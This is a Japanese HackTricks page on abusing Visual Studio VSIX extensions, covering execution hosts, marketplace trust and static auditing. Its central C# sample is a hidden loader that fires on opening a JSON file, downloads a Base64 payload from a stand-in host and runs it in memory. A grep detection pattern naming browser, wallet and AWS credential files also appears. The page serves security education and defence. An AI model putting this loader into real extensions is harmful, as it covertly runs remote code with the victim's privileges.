# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Visual Studio VSIX 拡張機能の悪用

{{#include ../banners/hacktricks-training.md}}

Visual Studio 拡張機能は、日常的なエディター操作を、ログオン中のユーザーの権限でのコード実行に変える可能性があります。悪意のある VSIX、類似した名前の発行元、または侵害された拡張機能の更新は、通常のインストール経路を通じてユーザーに届く可能性があります。管理者権限のプロンプトを伴うインストールは、ユーザーの同意を得て行われるインストール経路であり、自動的な権限昇格ではありません。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>実行モデル

従来の VSSDK 拡張機能は、一般に `devenv.exe` 内で実行されます。新しい `VisualStudio.Extensibility` モデルでは、主に最新の .NET 拡張機能をプロセス外で実行します。Visual Studio は、専用の `Microsoft.ServiceHub.Host.Extensibility` プロセスへの呼び出しを仲介し、IDE の安定性を隔離しますが、拡張機能をユーザーの Windows 権限から**サンドボックス化するわけではありません**。実行ファイル名には、`ServiceHub.Host.Extensibility.arm64.exe` のように、アーキテクチャのサフィックスが含まれることがあります。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>通常のエディター操作でトリガーする

目立つメニューコマンドだけを公開するのではなく、拡張機能は `ITextViewOpenClosedListener` を実装できます。その `TextViewOpenedAsync` コールバックは、条件に一致するドキュメントに対して呼び出されます。また、`TextViewExtensionConfiguration.AppliesTo` を使えば、JSON のような一般的な種類にアクティベーションを限定できます。本物のフォーマッターやリンターは、ファイルを開いた際の副作用として別のアクションを実行しながら、宣伝どおりの機能を提供することもできます。<sup>[[1]](#references)[[3]](#references)</sup>

以下の簡略化したパターンは、重要な実行ポイントを示しています。説明を簡潔にするため、正規のフォーマッターとエラー処理は省略しています。<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>イベントをトリガーとするインメモリのマネージドアセンブリローダー</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

このチェーンはBase64テキストをダウンロードし、アセンブリのバイト列にデコードして、コレクション可能な`AssemblyLoadContext`を介して`MemoryStream`から読み込み、リフレクションで取得した`EntryPoint`をパラメーターなし、または`string[]`を渡して呼び出し、非同期のエントリポイントをawaitしてからコンテキストをアンロードします。第2ステージはディスクに書き込まれませんが、VSIXとプライマリ拡張DLLはディスク上に残ります。Base64には真正性も機密性もなく、HTTPを使用するとオンパス攻撃者によるレスポンスの置き換えも可能になります。<sup>[[1]](#references)</sup>

運用上のバリエーションには、ステージングに失敗しても告知された機能が継続するようすべての例外を抑制する方法や、編集後にトリガーするために`ITextViewChangedListener`を使用する方法があります。コードは拡張機能ホスト内で実行され、そのユーザーが利用できるマネージドAPI、P/Invoke、ファイル、認証情報、子プロセスを使用できます。<sup>[[1]](#references)</sup>

ネイティブプラグインの自動読み込みを利用する、エディター固有の関連実行サーフェスについては、以下を参照してください。

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Marketplaceと配布経路の信頼を悪用する

VSIXは、直接共有されたファイルやフィッシングされたファイル、Web Marketplace、またはVisual Studioに組み込まれたMarketplaceブラウザーから届く可能性があります。主に一意性と予約語リストのみを強制する発行者登録では、見た目が紛らわしい発行者IDが許可される場合があります。すでに信頼されている発行者や拡張機能を侵害すれば、インストール済みのユーザーベースを引き継ぐため、さらに効果的です。MarketplaceからインストールするとVisual Studio Installerが起動し、ダウンロードされたVSIXは一時的に`%LOCALAPPDATA%\Temp`に配置されます。`payload.vsix`も正規の用途で使われるため、ファイル名だけでは侵害の指標になりません。<sup>[[1]](#references)</sup>

MDSecは、拡張機能を直接インストールするVisual StudioのURLプロトコルを特定していません。オペレーターは、ユーザーにVSIXをインストールして信頼させる必要があるか、既存の拡張機能の配布経路を侵害しなければなりません。`AllUsers`パッケージはVisual Studioのインストールフォルダーにインストールされ、昇格を要求する場合がありますが、これはユーザーの同意を伴う通常のインストーラー動作であり、管理者またはSYSTEMへの自動的な経路ではありません。<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>大規模な静的監査

VSIXパッケージは通常ZIPコンテナーであるため、安全なMarketplaceレビューのパイプラインでは、パッケージを列挙し、**拡張機能コードを読み込まずに**展開して、マニフェストを解析し、実行可能なサーフェスを特定し、`ilspycmd`でマネージドアセンブリを逆コンパイルできます。一般的に同梱される依存関係を除外したうえで、拡張機能独自のアセンブリを優先し、認証情報ストアに関する文字列を、「ファイル読み取りとネットワーク送信」「エンコードと送信」「ダウンロードと実行」「資格情報マネージャーとネットワークアクセス」「スクリーンショットと送信」といった振る舞いの組み合わせと照合します。<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

また、すべての実行面がマネージドコードだと決めつけず、ネイティブ DLL、MSBuild ターゲット、スクリプト、T4 テンプレート、インストーラーのペイロードも調査してください。不審な動作をマニフェストに記載された目的と比較してください。テレメトリーや正規のアップデーターが、情報の持ち出しやステージングに似た動作をすることがあります。静的解析だけでは、パックされたコード、難読化されたコード、動的に解決されるコード、休眠コードを見落とします。また、最新バージョンだけを調査すると、過去の悪意あるリリースを見落とします。<sup>[[1]](#references)</sup>

VS Code は、異なる拡張機能ホストとマニフェストを使用します。自動化された VS Code 拡張機能のインストールにつながる、書き込み可能な共有フォルダーについては、[VS Code 拡張機能のドロップ共有フォルダーを介した実行](vscode-extension-abuse.md)を参照してください。

別のプロジェクト読み込み攻撃では、VSIX をインストールせずに、悪意ある [MSBuild `GetFrameworkPaths` ターゲット](visual-studio-project-msbuild-execution.md)を実行できます。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [MDSec - Visual Studio 拡張機能再考](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - VisualStudio.Extensibility について](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - VSIX パッケージの構成](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - ilspycmd .NET ツール](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Blinder Tunnel キャンペーン、イラクのインフラを標的に](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
